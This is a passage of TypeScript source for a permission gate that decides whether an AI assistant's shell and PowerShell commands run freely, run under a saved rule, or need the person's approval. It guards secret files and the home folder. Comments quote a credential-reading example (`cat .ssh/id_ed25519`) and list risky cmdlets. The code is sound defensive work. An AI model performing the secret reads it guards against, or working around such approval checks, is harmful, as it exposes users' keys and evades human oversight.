    // ` *` rule, only an exact rule of the whole part with its redirects (docs/decisions/20261206-terminal-discard-redirects.md)
    const fileRedirect = p.redirects.some((r) => r.target && r.target.value !== '/dev/null')
    const isGit = c.value === 'git' && !c.quoted
    // git after a cd: its repository is the folder's (checked there) when the cd stayed inside the folder and no
    // repository sits on the way between (third review of #1035: `cd src && git status`)
    const gitAfterCd = isGit && movedCd && !subfolderOfRepo(cwd, i.folder)
    if (gitAfterCd) { allCovered = false; why ??= 'outside'; continue }
    // the read-only set holds in a project's folder, never in the home folder (a chat without a project): there it would
    // read the whole home folder (keys, mail, other projects) without a question
    // (nor in a folder above it, such as /Users or /)
    // (after a part that is not read-only, a read-only command with a path needs its own rule: roTakesPath)
    // (never a secret's file there either: `.env`, a key; the free reads above ask for those too)
    if (!homeOrAbove(i.folder, i.home) && !(changedBefore && roTakesPath(n)) && !namesSecret(n, cwd, free) && readOnly(n, p, gitAfterCd, cwd, isGit ? i.folder : cwd)) {
      if (c.value === 'cd') {
        const to = absOf(n.words[1]!.value, cwd, i.home)
        let real = to
        try { real = realpathSync(to) } catch {}
        if (real !== cwd) movedCd = true
        cwd = real
      }
      if (isGit) roGit.push(n)
      continue
    }
    // a part that names a secret place or a secret's file: never covered by a rule, never offered one (final security
    // review of #1345: a `cat *` rule of the home folder covered `cat .ssh/id_ed25519`)
    if (namesSecret(n, cwd, free) || !contentWalkSafe(n.words, cwd, i.home)) { allCovered = false; why ??= 'outside'; changedBefore = true; continue }
    // a wrapper that writes (nohup, time -o) never rides on a rule of the command inside it: the whole part, exactly
    const writes = wrapperWrites(n)
    const text = fileRedirect ? withRedirects(writes ? p.words.map((x) => x.raw).join(' ') : textOf(n), p) : writes ? p.words.map((x) => x.raw).join(' ') : textOf(n)
    // (in the home folder or above it, exact rules only: a ` *` rule there would reach every folder of the person)
    const starOk = !writes && !fileRedirect && !onlyExact(n, cwd, changedBefore) && !homeOrAbove(i.folder, i.home)
    const hit = n.unsafeEnv ? undefined : rules.find((r) => (!r.pattern.includes('*') || (starOk && starRuleHolds(n, cwd))) && patternMatches(r.pattern, text))
    if (hit) {
      if (!used.includes(hit)) used.push(hit)
      if (c.value === 'cd') { movedCd = true; cwd = absOf(n.words[1]?.value ?? i.home, cwd, i.home) }
      changedBefore = true
      continue
    }
    allCovered = false
    let offer = writes || fileRedirect ? (text.includes('*') ? null : text) : offerFor(n, i.folder, cwd, changedBefore)
    // a plain glob (`cp *.csv out/`): the exact line would read as a pattern, so the program's ` *` rule, as Claude Code
    // offers `cp:*` (asks audit #9); never for a runner of code, a shell or a build tool (their lines stay exact)
    // (the home folder: the exact line only, never a ` *` rule)
    if (offer && homeOrAbove(i.folder, i.home) && offer.endsWith(' *')) offer = text.includes('*') ? null : text
    if (!offer && globbed && !homeOrAbove(i.folder, i.home) && !writes && !fileRedirect && !n.unsafeEnv && !c.quoted && PLAIN.test(c.value) && !isRunner(c.value) && !BUILD_TOOLS.has(c.value) && !RUNNERS_OF_SCRIPTS.has(c.value)) offer = `${c.value} *`
    changedBefore = true
    if (!offer) why ??= 'unshowable'
    else if (!offers.includes(offer)) offers.push(offer)
    if (c.value === 'cd') { movedCd = true; cwd = absOf(n.words[1]?.value ?? i.home, cwd, i.home) }
  }
  // a git read next to a part a rule covered (`ffmpeg … && git status`): the run is not a no-click one, so the
  // repository's hooks would run in it (main/terminal.ts aiTabEnv); the git read then needs a rule of its own, as in
  // Claude Code (review of #1001)
  if (allCovered && used.length && roGit.length) {
    const lacking: string[] = []
    for (const g of roGit) {
      const text = textOf(g)
      const hit = rules.find((r) => patternMatches(r.pattern, text))
      if (hit) { if (!used.includes(hit)) used.push(hit) } else if (!lacking.includes(text)) lacking.push(text)
    }
    if (lacking.length) return lacking.some((t) => t.includes('*')) ? { kind: 'ask', offer: [], why: 'unshowable' } : { kind: 'ask', offer: lacking.slice(0, OFFER_MAX) }
  }
  if (allCovered) return { kind: 'allow', rules: used }
  if (why) return { kind: 'ask', offer: [], why }
  if (offers.length > OFFER_MAX) return { kind: 'ask', offer: [], why: 'too many' }
  return { kind: 'ask', offer: offers }
}

/** Does a PowerShell command's word name a secret place or a secret's file, from `cwd` (as written, or by the system's
 * real path)? */
function winNamesSecret(words: readonly PsWord[], cwd: string, roots: readonly string[], fs: WinFs): boolean {
  for (const w of words) {
    if (w.param) continue
    for (const v of [w.value, ...w.value.split('=').slice(1)]) {
      if (!v) continue
      const abs = win32.resolve(cwd, v)
      if (secretPath(abs, roots)) return true
      const real = fs.realpath(abs)
      if (real && secretPath(real, roots)) return true
    }
  }
  return false
}

/** Windows PowerShell (docs/decisions/20261203-terminal-rules-powershell.md; lines of several commands:
 * 20261206-terminal-always-allow-windows.md): statements (`;`) and pipes (`|`) of plain commands with constant
 * words (terminal-rules-ps.ts psLine), else asked with no Always. Each command is read on its own, by its name through
 * 5.1's aliases: the read-only cmdlets run with no click in a project's folder (and get their exact line offered
 * elsewhere), every other cmdlet, alias or built-in function is never covered; a program gets what it gets on POSIX
 * (the same never-rules, ` *` table and offers), on the words PowerShell passes it. The commands are combined as POSIX
 * decide() combines its parts: all covered runs, one never covered takes the Always button away, else the missing
 * ones are offered. */
function decidePowerShell(i: MatchInput): Decision {
  const fs = i.winFs ?? realWinFs(gitRunsPrograms)
  // a share or a device as the folder: no rule is kept or matched there
  if (!winDriveFolder(i.folder)) return { kind: 'ask', offer: [], why: 'outside' }
  const statements = psLine(i.command, { discard: true })
  if (!statements) return { kind: 'ask', offer: [], why: 'form' }
  const several = statements.length > 1 || statements[0]!.length > 1
  const rules = i.rules.filter((r) => ruleHoldsIn(r, i.folder, i.home, 'win32'))
  const roHere = !winWithin(i.home, i.folder)
  const used: TermRule[] = []
  const offers: string[] = []
  let why: NoAlways | undefined
  let allCovered = true
  /** git reads the read-only set covered */
  const roGit: Normal[] = []
  /** a command before this one was not read-only (it may have changed the folder's files) */
  let changedBefore = false
  for (const pipe of statements) {
    /** a cmdlet earlier in this pipe (its objects may name files a later cmdlet would bind and read) */
    let cmdletBefore = false
    for (let k = 0; k < pipe.length; k++) {
      const r = psPart(pipe[k]!, { piped: k > 0, cmdletBefore, several, changedBefore }, i, rules, roHere, fs)
      if (r.cmdlet) cmdletBefore = true
      if (r.kind === 'ro') { if (r.git) roGit.push(r.git); continue }
      if (r.kind === 'rule') { if (!used.includes(r.rule)) used.push(r.rule); changedBefore = true; continue }
      allCovered = false
      changedBefore = true
      if (r.kind === 'offer') { if (!offers.includes(r.text)) offers.push(r.text); continue }
      if (r.why === 'never') why = 'never'
      else why ??= r.why
    }
  }
  // a git read next to a command a rule covered: the run is not a no-click one, so the repository's hooks would run in
  // it; the git read then needs a rule of its own, as on POSIX (review of #1001)
  if (allCovered && used.length && roGit.length) {
    const lacking: string[] = []
    for (const g of roGit) {
      const text = textOf(g)
      const hit = rules.find((r) => patternMatches(r.pattern, text))
      if (hit) { if (!used.includes(hit)) used.push(hit) } else if (!lacking.includes(text)) lacking.push(text)
    }
    if (lacking.length) return lacking.some((t) => t.includes('*')) ? { kind: 'ask', offer: [], why: 'unshowable' } : { kind: 'ask', offer: lacking.slice(0, OFFER_MAX) }
  }
  if (allCovered) return { kind: 'allow', rules: used }
  if (why) return { kind: 'ask', offer: [], why }
  if (offers.length > OFFER_MAX) return { kind: 'ask', offer: [], why: 'too many' }
  return { kind: 'ask', offer: offers }
}

type PsPartResult = ({ kind: 'ro'; git?: Normal } | { kind: 'rule'; rule: TermRule } | { kind: 'offer'; text: string } | { kind: 'ask'; why: NoAlways }) & { cmdlet?: boolean }

/** One command of a PowerShell line: read-only (no click), covered by a rule, the line to offer, or asked with no
 * Always (and why). `cmdlet` marks a cmdlet, for the pipe check of the commands after it. */
function psPart(words: PsWord[], at: { piped: boolean; cmdletBefore: boolean; several: boolean; changedBefore: boolean }, i: MatchInput, rules: TermRule[], roHere: boolean, fs: WinFs): PsPartResult {
  const cmd = psCommand(words[0]!.value)
  if (cmd.kind === 'keyword') return { kind: 'ask', why: 'form' }
  if (cmd.kind === 'never') return { kind: 'ask', why: 'never' }
  // the command as PowerShell resolves it (an alias as its cmdlet, a program by its lower-case name): what the rules
  // match and what Always offers
  const head: Word = { raw: cmd.name, value: cmd.name, quoted: false, glob: false }
  const n: Normal = { words: [head, ...words.slice(1)], unsafeEnv: null, wrapperArgs: [], wrappers: [] }
  const text = textOf(n)
  if (cmd.kind === 'cmdlet' && PS_OFFER_CMDLETS.has(cmd.name)) {
    // a cmdlet that only reads, computes or prints (Get-Date, Test-Path, Sort-Object, ...): never no-click, its exact
    // line offered and covered by that exact rule, as a program's
    if (psOfferParamRefused(words)) return { kind: 'ask', why: 'never', cmdlet: true }
    // after a pipe only the ones that shape objects and bind no path from them (Test-Path would bind a file's path)
    if (at.piped && !PS_PIPE_SHAPERS.has(cmd.name)) return { kind: 'ask', why: 'form', cmdlet: true }
    if (PS_PATH_CMDLETS.has(cmd.name) && !winPathsInside(words, i.folder, i.folder, fs)) return { kind: 'ask', why: 'outside', cmdlet: true }
    // a wildcard in a path cmdlet's word (`Get-FileHash ?`, `Test-Path -Path ?`): it may match a junction that points
    // outside the folder, and an exact rule would cover whatever it matches later
    if (PS_PATH_CMDLETS.has(cmd.name) && words.slice(1).some((w) => !w.param && w.glob)) return { kind: 'ask', why: 'outside', cmdlet: true }
    const hit = rules.find((r) => !r.pattern.includes('*') && r.pattern === text)
    if (hit) return { kind: 'rule', rule: hit, cmdlet: true }
    return text.includes('*') ? { kind: 'ask', why: 'unshowable', cmdlet: true } : { kind: 'offer', text, cmdlet: true }
  }
  if (cmd.kind === 'cmdlet') {
    // only the read-only cmdlets; any other one (Invoke-*, Start-Process, Add-Type, Set-*, New-*, Remove-*, ...) never
    if (!['Get-ChildItem', 'Get-Content', 'Select-String', 'Get-Location', 'Set-Location', 'Write-Output', 'Get-Item'].includes(cmd.name)) return { kind: 'ask', why: 'never', cmdlet: true }
    // a folder change in a line of several commands: the later ones would run in another folder (not followed here)
    if (at.several && cmd.name === 'Set-Location') return { kind: 'ask', why: 'form', cmdlet: true }
    if (at.piped) {
      // after a pipe a cmdlet binds its input by property name: a file object, or a line of Get-Content (it carries
      // PSPath), makes Select-String, Get-Content or Get-Item read the file it names. Only Select-String on the text of
      // programs, with no path of its own
      if (cmd.name !== 'Select-String' || at.cmdletBefore) return { kind: 'ask', why: 'form', cmdlet: true }
      const bound = bindReadOnly(cmd.name, words.slice(1))
      if (!bound || bound.some((b) => b.param.kind === 'path' || b.param.kind === 'wildpath')) return { kind: 'ask', why: 'form', cmdlet: true }
    }
    // in the folder, or (a free read: docs/decisions/20261210-free-reads-like-claude-code.md) anywhere in the home folder
    // from a folder in it, never a secret place or a secret's file (by the path written and its real path)
    const inFolder = winPathsInside(words, i.folder, i.folder, fs)
    const inHome = winWithin(i.folder, i.home) && winPathsInside(words, i.folder, i.home, fs)
    if (!inFolder && !inHome) return { kind: 'ask', why: 'outside', cmdlet: true }
    const secret = winNamesSecret(words.slice(1), i.folder, secretRoots(i.home, i.secret ?? []), fs)
    // a wildcard in a word bound as a path (`gc ?`, `gci -Path ?`), or in any word this cannot bind: it may match a
    // junction that points outside the folder; asked with no Always (a -Filter name pattern stays)
    if (words.slice(1).some((w) => w.glob)) {
      const bound = bindReadOnly(cmd.name, words.slice(1))
      if (!bound || bound.some((b) => (b.param.kind === 'wildpath' || b.param.kind === 'path') && b.word.glob)) return { kind: 'ask', why: 'outside', cmdlet: true }
    }
    // the paths were checked before the line runs: after a command that is not read-only (a build may turn `out` into
    // a junction outside the folder) a cmdlet with a path is not a no-click read; it needs its own exact rule (security
    // review of #1141)
    if ((roHere || inHome) && !secret && !(at.changedBefore && psTakesPath(cmd.name, words)) && psReadOnly(cmd.name, words)) return { kind: 'ro', cmdlet: true }
    if (!inFolder) return { kind: 'ask', why: 'outside', cmdlet: true }
    // anything else of theirs (another flag, the home folder): the exact line, never a ` *` rule
    const hit = rules.find((r) => !r.pattern.includes('*') && r.pattern === text)
    if (hit) return { kind: 'rule', rule: hit, cmdlet: true }
    return text.includes('*') ? { kind: 'ask', why: 'unshowable', cmdlet: true } : { kind: 'offer', text, cmdlet: true }
  }
  // a program: POSIX's never-rules (shells with -c, runners reading their input, a runner with no script after a pipe,
  // installs, git's other repositories, ffmpeg's protocols, ...), on the words as PowerShell passes them
  // (`py` and `pythonw`, the Python launcher, are runners there too)
  if (never(n, at.piped, i.folder)) return { kind: 'ask', why: 'never' }
  // a git read anywhere in the home folder (`git -C <dir> log`), as on POSIX
  if (cmd.name === 'git' && !at.changedBefore && !words.some((w) => w.glob) && winWithin(i.folder, i.home) && gitFreeRead(n.words, i.folder, i.home, secretRoots(i.home, i.secret ?? []), fs.gitRunsPrograms) !== null) return { kind: 'ro', git: n }
  if (n.words.slice(1).some((w) => LEAVES.test(w.value) && !(/^-C/.test(w.value) && CONTEXT_C.has(cmd.name)))) return { kind: 'ask', why: 'outside' }
  if (!winPathsInside(words, i.folder, i.folder, fs, { program: true })) return { kind: 'ask', why: 'outside' }
  // git reads, as on POSIX (PowerShell passes no glob to a program: a `*` goes to git as written; still asked)
  if (cmd.name === 'git' && roHere && !words.some((w) => w.glob) && gitReadOk(n.words, i.folder, fs.gitRunsPrograms)) return { kind: 'ro', git: n }
  const starOk = !onlyExact(n, i.folder, at.changedBefore) && starRuleHolds(n, i.folder, false)
  const hit = rules.find((r) => (starOk || !r.pattern.includes('*')) && patternMatches(r.pattern, text))
  if (hit) return { kind: 'rule', rule: hit }
  const offer = offerFor(n, i.folder, i.folder, at.changedBefore, false)
  return offer ? { kind: 'offer', text: offer } : { kind: 'ask', why: 'unshowable' }
}

// ------------------------------------------------------------------ the person's words

/** the folder's last name, for the plain sentence ("in the folder Site") */
export function folderName(folder: string, home: string): string {
  if (folder === home) return '~'
  return folder.split(/[\\/]/).filter(Boolean).pop() || folder
}

/** A line's parts as the rules read them (wrappers and nothing else stripped), or null when the line is not one this
 * file reads (decide then asks with no Always). For checks of their own on top of decide (common/github-mode.ts). */
export function lineParts(command: string): Normal[] | null {
  const toks = tokenize(command)
  const parts = toks ? partsOf(toks) : null
  return parts ? parts.map(normalize) : null
}
